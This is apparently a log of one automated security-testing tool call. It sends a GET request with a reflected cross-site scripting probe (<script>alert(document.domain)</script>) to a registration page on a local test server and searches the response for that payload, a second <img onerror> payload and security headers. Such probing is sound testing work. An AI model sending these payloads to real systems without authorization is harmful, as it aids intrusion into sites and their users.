# Tool Call Report: do_http_request

## Basic Info

- **Tool**: do_http_request
- **Task**: 1-4-2
- **Call ID**: 3ELKbS2Of8pYI5kA84pjEXhVWKv

## Parameters

### Raw AI Response

(not available - preset params mode)

### Parsed Parameters (YAML)

``````````yaml
https: auto
keyword: <script>
method: GET
query-params: name=<script>alert(document.domain)</script>&password=testpass1234
redirect-times: 0
regexp-match: <script>alert\(document\.domain\)</script>|<img src=x onerror=alert\(1\)>|Content-Security-Policy|X-XSS-Protection
show-request: "yes"
timeout: 10
url: http://127.0.0.1:32790/accounts/register/step1
``````````

## Execution Result

(empty)

## STDOUT

``````````
[info] mode: URL (GET http://127.0.0.1:32790/accounts/register/step1)
[info] request packet (274 bytes):
GET /accounts/register/step1?name=%3Cscript%3Ealert%28document.domain%29%3C%2Fscript%3E&password=testpass1234 HTTP/1.1
Host: 127.0.0.1:32790
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36


[info] remote 127.0.0.1:32790 is open
[info] dns: 220ns, connect: 156.733µs, server: 13.915071ms, total: 14.578512ms
[info] response: HTTP/1.1 301 Moved Permanently (body size: 0)
[info] request packet [size:274] saved to /home/djx/yakit-projects/temp/http-request-918585486.txt
[info] response packet [size:390] saved to /home/djx/yakit-projects/temp/http-response-2372124126.txt
[info] response packet (390 bytes):
HTTP/1.1 301 Moved Permanently
Date: Thu, 28 May 2026 07:14:40 GMT
Server: WSGIServer/0.2 CPython/3.9.2
Content-Type: text/html; charset=utf-8
Location: /accounts/register/step1/?name=%3Cscript%3Ealert%28document.domain%29%3C%2Fscript%3E&password=testpass1234
X-Content-Type-Options: nosniff
Referrer-Policy: same-origin
Cross-Origin-Opener-Policy: same-origin
Connection: close


[info] searching keyword pattern: <script>
[info] searching regexp pattern: <script>alert\(document\.domain\)</script>|<img src=x onerror=alert\(1\)>|Content-Security-Policy|X-XSS-Protection
``````````

## STDERR

(empty)
